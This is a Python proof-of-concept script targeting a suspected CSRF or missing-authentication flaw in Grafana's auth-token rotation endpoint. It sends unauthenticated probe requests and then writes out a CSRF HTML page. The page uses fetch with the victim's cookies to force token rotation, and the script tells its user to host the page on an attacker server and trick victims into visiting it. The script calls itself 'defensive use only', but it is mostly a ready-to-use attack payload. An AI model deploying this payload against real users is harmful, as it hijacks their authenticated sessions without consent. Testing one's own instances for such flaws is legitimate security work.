#!/usr/bin/env python3
"""
Grafana Auth Token Rotation - CSRF / Missing Auth Middleware
Endpoint: POST /api/user/auth-tokens/rotate (No explicit auth middleware)

The auth token rotation endpoint appears to lack explicit authentication
middleware in the route registration (pkg/api/api.go). While it may rely
on session cookies internally, weak CSRF protections could allow attackers
to force token rotation on victim sessions.

DEFENSIVE USE ONLY - For testing your own Grafana instances.
"""

import requests
import sys
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)


def test_token_rotation_csrf(base_url):
    """Test auth token rotation endpoint for CSRF vulnerability"""
    print("=== Grafana Auth Token Rotation CSRF PoC ===\n")

    # Test 1: Without any auth
    print("[*] Test 1: POST /api/user/auth-tokens/rotate without auth...")
    r = requests.post(
        f"{base_url}/api/user/auth-tokens/rotate",
        verify=False,
        headers={"Content-Type": "application/json"},
    )
    print(f"    Response: HTTP {r.status_code}")
    if r.status_code != 401:
        print(f"    [!] UNEXPECTED - Endpoint did not return 401!")
        print(f"    [!] Response: {r.text[:200]}")
    else:
        print(f"    [OK] Returns 401 without auth")

    # Test 2: GET variant
    print("\n[*] Test 2: GET /user/auth-tokens/rotate without auth...")
    r = requests.get(
        f"{base_url}/user/auth-tokens/rotate",
        verify=False,
        allow_redirects=False,
    )
    print(f"    Response: HTTP {r.status_code}")
    if r.status_code in (301, 302, 307):
        location = r.headers.get("Location", "N/A")
        print(f"    Redirect to: {location}")

    # Test 3: Generate CSRF HTML payload
    print("\n[*] CSRF HTML Payload (for testing with authenticated session):")
    csrf_html = f"""
<!DOCTYPE html>
<html>
<head><title>Grafana Token Rotation CSRF PoC</title></head>
<body>
  <h1>Loading...</h1>
  <script>
    // CSRF attack: Force token rotation on victim's session
    fetch('{base_url}/api/user/auth-tokens/rotate', {{
      method: 'POST',
      credentials: 'include',
      headers: {{'Content-Type': 'application/json'}},
      body: '{{}}'
    }}).then(r => {{
      document.body.innerHTML = '<h1>Token rotation status: ' + r.status + '</h1>';
    }});
  </script>
</body>
</html>
"""
    with open("csrf_token_rotation.html", "w") as f:
        f.write(csrf_html)
    print(f"    Saved to csrf_token_rotation.html")
    print(f"    Host this on attacker server and trick victim into visiting")


if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python3 auth_token_csrf.py <grafana_url>")
        sys.exit(1)

    test_token_rotation_csrf(sys.argv[1])
